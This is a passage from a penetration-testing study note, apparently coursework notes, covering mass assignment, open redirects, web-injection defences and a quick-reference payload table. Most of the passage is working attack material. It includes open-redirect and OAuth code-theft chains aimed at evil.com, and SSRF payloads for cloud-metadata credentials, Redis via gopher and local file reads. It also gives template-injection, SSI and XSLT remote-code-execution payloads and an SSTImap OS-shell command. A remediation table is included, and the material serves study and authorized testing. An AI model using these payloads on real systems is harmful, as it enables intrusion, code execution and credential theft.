curl -s "http://<TARGET_IP>/api/profile/5" | python3 -m json.tool
# Add every returned key to PUT body with modified values
```

> [!note] Mass assignment is the same escalation class as the GraphQL mutation-input privesc — any bound field mapping to a privileged attribute (role, `isAdmin`, price, owner) is a candidate. See [[Class notes/HTB Academy/CWES Claude/API Attacks|API Attacks]].

---

## Open Redirect

App redirects to a user-controlled URL. Used to phish, bypass URL validation, steal OAuth tokens, or chain with SSRF. (Not an injection into the server, but a server-emitted redirect the attacker controls — hence its home alongside SSRF.)

### Identify

```bash
# Parameters that commonly hold redirect destinations:
# ?redirect=, ?url=, ?next=, ?return=, ?returnTo=, ?goto=, ?redir=, ?destination=

# Test with external URL
curl -sv "http://<TARGET_IP>/login?redirect=https://evil.com" 2>&1 | grep -i location
# Look for: Location: https://evil.com

# Check response body for redirects too (JS-based)
curl -s "http://<TARGET_IP>/logout?next=https://evil.com" | grep -i "window.location\|href="
```

### Filter Bypass

```bash
# Whitelist bypass — trick validation to allow external URL
curl -sv "http://<TARGET_IP>/redirect?url=https://evil.com%2F@target.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=https://target.com.evil.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=//evil.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=https:evil.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=https://evil%E3%80%82com" 2>&1 | grep location  # Unicode dot

# Substring / starts-with check bypass
curl -sv "http://<TARGET_IP>/redirect?url=https://target.com@evil.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=https://evil.com?target.com" 2>&1 | grep location
curl -sv "http://<TARGET_IP>/redirect?url=https://evil.com#target.com" 2>&1 | grep location

# Double URL encoding
curl -sv "http://<TARGET_IP>/redirect?url=%2568ttps://evil.com" 2>&1 | grep location
```

### Exploitation Chains

```bash
# 1. Phishing — victim sees the legit domain before the bounce
#    https://target.com/redirect?url=https://evil.com/fake-login

# 2. OAuth code theft — the redirect_uri goes on the AUTHORIZATION request.
#    Providers validate redirect_uri against an allowlist; an open redirect ON an
#    allowlisted host satisfies that check, then forwards the ?code onward:
#    https://idp.com/authorize?client_id=<id>&response_type=code
#      &redirect_uri=https://target.com/redirect%3Furl%3Dhttps://evil.com
#    Then exchange it: POST /token with code + client_id. See [[Techniques/OAuth-OIDC-SAML|OAuth-OIDC-SAML]].

# 3. SSRF filter bypass — app validates redirect URL then fetches it server-side:
#    https://<target>/fetch?url=https://<target>/redirect?url=http://169.254.169.254/
```

---

## Prevention (Know the Defenses)

What you're up against per class, and where each control still leaks — useful for the remediation section of a report.

| Class | Control | Residual gap |
|---|---|---|
| **SSRF** | Allowlist destination hosts | The only control that really works. A *blocklist* loses to decimal/octal/IPv6 encodings, `nip.io`, and redirects |
| **SSRF** | Validate the URL, then fetch | Classic TOCTOU — DNS rebinding re-resolves between check and fetch. Resolve **once** and connect to that IP |
| **SSRF** | IMDSv2 (session tokens) | Only helps if IMDSv1 is actually *disabled* — it stays enabled by default on older instances. Also set the hop limit to 1 |
| **SSTI** | Never concatenate user input into a template | The actual fix. Pass it as a **context variable**, not template source |
| **SSTI** | Sandboxed / logic-less engine | Sandboxes get escaped routinely; logic-less (Mustache) removes the RCE primitive at a feature cost |
| **SSI** | Disable `exec`/`include` directives; don't serve user content as `.shtml` | `Options +Includes` on a writable/user-fed path is what enables it |
| **XSLT** | Lock `FEATURE_SECURE_PROCESSING`; disable extension functions / scripting | `document()` LFI/SSRF survives most lockdowns — restrict what the processor may read |
| **Mass assignment** | Explicit allowlist binding (strong params, `$fillable`, DTOs) | A `permit!` / `$guarded = []` / `{...req.body}` escape hatch reopens it |
| **Open redirect** | Relative paths only, or an allowlist | Substring/prefix checks lose to `target.com.evil.com`, `@`, `//`, and Unicode dots |

> [!warning]
> SSRF blocklists are the single most common failed remediation. If a report says "we block 169.254.169.254", retest with `2130706433`, `[::1]`, `127.0.0.1.nip.io`, and an attacker-hosted 302 — at least one usually still lands.

---

## Quick Reference

| Goal | Payload / Command |
|---|---|
| Confirm SSRF | point param at `nc -lnvp 8001` listener |
| SSRF internal port scan | `ffuf ... -d "url=http://127.0.0.1:FUZZ/" -fr "<closed-port-error>"` |
| SSRF cloud metadata (AWS) | `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/` |
| SSRF IP filter bypass | `http://2130706433/` · `http://0x7f000001/` · `http://0/` · `http://[::ffff:7f00:1]/` · `7f000001.nip.io` |
| SSRF DNS rebinding | `make-<allowed-ip>-rebind-127.0.0.1-rr.1u.ms` — repeat until a fetch lands on the internal IP |
| SSRF via PDF generator | `<iframe src="file:///etc/passwd">` in rendered HTML |
| SSRF LFI | `url=file:///etc/passwd` |
| SSRF → forged POST | `gopher://host:port/_POST%20...` (double URL-encode; target libcurl **< 8.22** only) |
| SSRF single-line command (any curl) | `dict://127.0.0.1:6379/CONFIG%20SET%20dir%20/tmp` or one-line `gopher://…/_CMD` |
| SSTI polyglot probe | `${{<%[%'"}}%\.` |
| SSTI engine fingerprint | `{{7*7}}` → `{{7*'7'}}` (Jinja2: `7777777`; **`49` = Twig *or* Nunjucks**) |
| Split Twig vs Nunjucks | `{{range}}` → function source on Nunjucks, empty on Twig |
| Logic-less engine check | `{{7*7}}` empty (Mustache) or parse error (Handlebars); `{{this}}` reflects |
| Node SSTI universal RCE | `process.getBuiltinModule("child_process").execSync("id").toString()` (CJS + ESM) |
| Nunjucks RCE | `{{range.constructor("return process.getBuiltinModule('child_process').execSync('id')")()}}` |
| Pug RCE | `#{global.process.getBuiltinModule('child_process').execSync('id')}` |
| EJS RCE | `<%= process.getBuiltinModule("child_process").execSync("id") %>` |
| SSTI test surface | not just params — headers, cookies, JSON body fields |
| Jinja2 RCE | `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` |
| Twig RCE | `{{ ['id'] \| filter('system') }}` |
| Freemarker RCE | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity RCE (no tools) | `#set($s='')#set($rt=$s.getClass().forName('java.lang.Runtime'))…exec('id')` (see section) |
| SSTImap shell | `python3 sstimap.py -u "<url>?name=test" --os-shell` |
| SSI RCE | `<!--#exec cmd="id" -->` (needs `+Includes` + mod_cgi; `printenv` works without) |
| SSI via header (log poisoning) | `curl -A '<!--#exec cmd="id" -->' <target>` |
| XSLT confirm | inject `<` to break the transform |
| XSLT fingerprint | `<xsl:value-of select="system-property('xsl:vendor')"/>` |
| XSLT file read | `document('<xml file>')` (XML only) · Saxon: `unparsed-text('/etc/passwd')` |
| XSLT SSRF | `document('http://…')` — Java/Saxon yes; modern libxslt no |
| XSLT RCE (PHP) | `<xsl:value-of select="php:function('system','id')" />` |
| XSLT RCE (Java/Xalan) | `rt:exec($rtobject,'id')` via `java.lang.Runtime` extension namespace (off by default on current JDKs) |
| XSLT RCE (.NET) | `<msxsl:script language="C#">` inline code block |
| Mass assignment | add `role`/`isAdmin` to register/update body; enumerate keys from GET response |
| Open redirect | `?redirect=https://evil.com`; bypass with `target.com@evil.com`, `//evil.com`, Unicode dot |
| Open redirect → OAuth theft | allowlisted-host redirect forwards `?code` to attacker |

---

> [!note] **See also** — service-side targets reached *through* SSRF/gopher: [[Services/Database Services/Redis|Redis]] (gopher → `CONFIG SET`/cron RCE on Redis < 7), [[Services/Database Services/PostgreSQL|PostgreSQL]], [[Services/Database Services/MySQL|MySQL]], and [[Services/Email/SMTP|SMTP]].

---

*Created: 2026-07-14*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
